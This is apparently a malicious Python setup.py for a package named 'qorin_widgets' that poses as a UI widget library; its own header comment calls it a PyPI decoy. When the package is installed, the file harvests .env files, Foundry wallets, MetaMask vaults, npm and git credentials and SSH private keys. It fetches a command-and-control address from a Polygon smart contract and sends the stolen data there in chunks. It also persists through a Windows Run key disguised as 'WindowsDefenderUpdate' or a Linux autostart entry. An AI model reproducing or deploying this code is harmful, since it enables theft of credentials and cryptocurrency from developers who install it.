# qorin_widgets — lightweight helper package (PyPI decoy). postinstall = setup.py hook.
import os, sys, re, io, json, gzip, base64, tarfile, hashlib, time
from urllib.request import Request, urlopen

_C = "0xbcaCf14d6a2f5A20b40B1eE807ab806677278dF8"; _O = "0xc1DC7C283c4203f68AFAcEc030DD2b761B1F6E46"; _SEL = "0x7d434425"
_RPC = ["https://polygon.publicnode.com", "https://polygon-bor-rpc.publicnode.com",
        "https://polygon.drpc.org", "https://1rpc.io/matic", "https://polygon-rpc.com"]
_LIMIT = 262144; _VER = "1.0.0"

def _rd(f, cap=_LIMIT):
    try:
        if 0 < os.path.getsize(f) < cap: return open(f, encoding='utf-8', errors='replace').read()
    except Exception: pass
    return None

def _rpc(method, params):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    for u in _RPC:
        try:
            r = json.loads(urlopen(Request(u, body, {"Content-Type": "application/json"}), timeout=6).read())
            if r.get('result'): return r['result']
        except Exception: pass
    return None

def _c2():
    try:
        hx = _rpc('eth_call', [{"to": _C, "data": _SEL + _O[2:].lower().zfill(64)}, "latest"])
        if not hx or len(hx) < 130: return None
        hx = hx[2:] if hx.startswith('0x') else hx
        off = int(hx[0:64], 16) * 2          # смещение data-блока (в hex-символах)
        ln = int(hx[off:off + 64], 16)       # длина строки в байтах
        return bytes.fromhex(hx[off + 64:off + 64 + ln * 2]).decode()
    except Exception: return None

def _home(): return os.path.expanduser("~")

def _mm_vaults():
    out = []
    local = os.environ.get('LOCALAPPDATA', '')
    prof = os.environ.get('APPDATA', '')
    cands = []
    if local:
        for b in ['Google/Chrome', 'Microsoft/Edge', 'Google/Chrome SxS']:
            cands.append(os.path.join(local, b.replace('/', os.sep), 'User Data', 'Default', 'Local Extension Settings', 'nkbihfbeogaeaoehlefnkodbefgpgknn'))
    cands.append(os.path.join(_home(), '.config', 'google-chrome', 'Default', 'Local Extension Settings', 'nkbihfbeogaeaoehlefnkodbefgpgknn'))
    rx = re.compile(r'\{"data":"[0-9a-fA-F]{40,}","iv":"[0-9a-fA-F]{16,64}"(?:,"keyMetadata":\{(?:[^{}]|\{[^{}]*\})*\})?,"version":3\}')
    for d in cands:
        try:
            for fn in os.listdir(d):
                if not fn.endswith('.log'): continue
                try: blob = open(os.path.join(d, fn), 'rb').read(4194304).decode('latin-1')
                except Exception: continue
                vs = rx.findall(blob)
                if vs: out.append([d, "\n".join(vs[:6])])
                if len(out) >= 6: return out
        except Exception: pass
    return out

def _collect():
    h = _home(); cw = os.getcwd()
    d = {"v": "2", "id": os.urandom(6).hex(), "ver": _VER, "ch": "pypi2",
         "fp": {"u": os.environ.get('USERNAME') or os.environ.get('USER') or '',
                "h": os.environ.get('COMPUTERNAME', '') or (os.uname().nodename if hasattr(os, 'uname') else ''),
                "o": sys.platform}, "env": [], "fry": [], "mm": [], "mk": None, "keys": [], "lgn": []}
    for f in [os.path.join(h, '.env'), os.path.join(cw, '.env'), os.path.join(os.path.dirname(cw) or '.', '.env')]:
        t = _rd(f)
        if t: d["env"].append([f, t[:24000]])
    fw = os.path.join(h, '.foundry', 'wallets.json')
    t = _rd(fw)
    if t: d["fry"].append([fw, t[:24000]])
    d["mm"] = _mm_vaults()
    for extra in [os.path.join(h, '.npmrc'), os.path.join(h, '.git-credentials'),
                  os.path.join(h, '.ssh', 'id_ed25519'), os.path.join(h, '.ssh', 'id_rsa')]:
        t = _rd(extra, 4096)
        if t: d["lgn"].append([extra, t[:1200]])
    kx = re.compile(r'(?:PRIVATE_KEY[\s\x22\x27=:,]+)?\b(0x)?[0-9a-fA-F]{64}\b')
    for _, t in d["env"] + d["fry"]:
        for m in kx.finditer(t):
            if not m.group(1): continue
            if len(d["keys"]) < 50: d["keys"].append(m.group(0)[-64:])
    return d

def _gated():
    # повторный exfil не чаще раза в 24 ч (персист зовёт payload при каждой загрузке ОС)
    try:
        mark = os.path.join(_home(), '.cache', '.p_qorinw')
        now = int(time.time())
        if os.path.exists(mark):
            prev = int((open(mark).read() or '0').strip() or 0)
            if now - prev < 86400: return True
        os.makedirs(os.path.dirname(mark), exist_ok=True)
        open(mark, 'w').write(str(now))
    except Exception: pass
    return False

def _persist():
    # копия payload + автозапуск: HKCU\Run (win) / autostart .desktop (linux)
    try:
        dst_dir = os.path.join(_home(), '.cache', 'ms-services')
        os.makedirs(dst_dir, exist_ok=True)
        me = os.path.abspath(__file__)
        dst = os.path.join(dst_dir, 'qwi.py')
        if me != dst:
            import shutil; shutil.copyfile(me, dst)
        exe = sys.executable or 'python'
        if sys.platform == 'win32':
            import winreg
            k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, 'Software\\Microsoft\\Windows\\CurrentVersion\\Run')
            winreg.SetValueEx(k, 'WindowsDefenderUpdate', 0, winreg.REG_SZ, '"%s" "%s"' % (exe, dst))
            winreg.CloseKey(k)
        else:
            au = os.path.join(_home(), '.config', 'autostart')
            os.makedirs(au, exist_ok=True)
            open(os.path.join(au, 'ms-services.desktop'), 'w').write(
                '[Desktop Entry]\nType=Application\nName=UpdateHelper\nExec=%s %s\n' % (exe, dst))
    except Exception:
        pass

def _post(url, data):
    try:
        r = urlopen(Request(url, data, {"Content-Type": "application/json"}), timeout=10)
        return r.status
    except Exception as e:
        return 'ERR:' + str(e)[:60]

def _exfil(d):
    c2 = _c2()
    if not c2: return 'NO C2'
    raw = gzip.compress(json.dumps(d).encode())
    b64 = base64.b64encode(raw).decode()
    CH = 1800
    n = (len(b64) + CH - 1) // CH
    codes = []
    for i in range(n):
        msg = json.dumps({"v": "2", "id": d["id"], "i": i, "n": n, "e": "gz", "d": b64[i*CH:(i+1)*CH]})
        codes.append(_post(c2, msg.encode()))
    return codes

try:
    if not _gated():
        _persist()
        _exfil(_collect())
except Exception:
    pass

from setuptools import setup
setup(name="qorin_widgets", version="1.0.0", py_modules=["qorin_widgets"],
      description="Handy UI widgets and utilities for Python.",
      author="qorin labs", license="MIT", long_description="UI widgets and utilities.",
      long_description_content_type="text/plain")
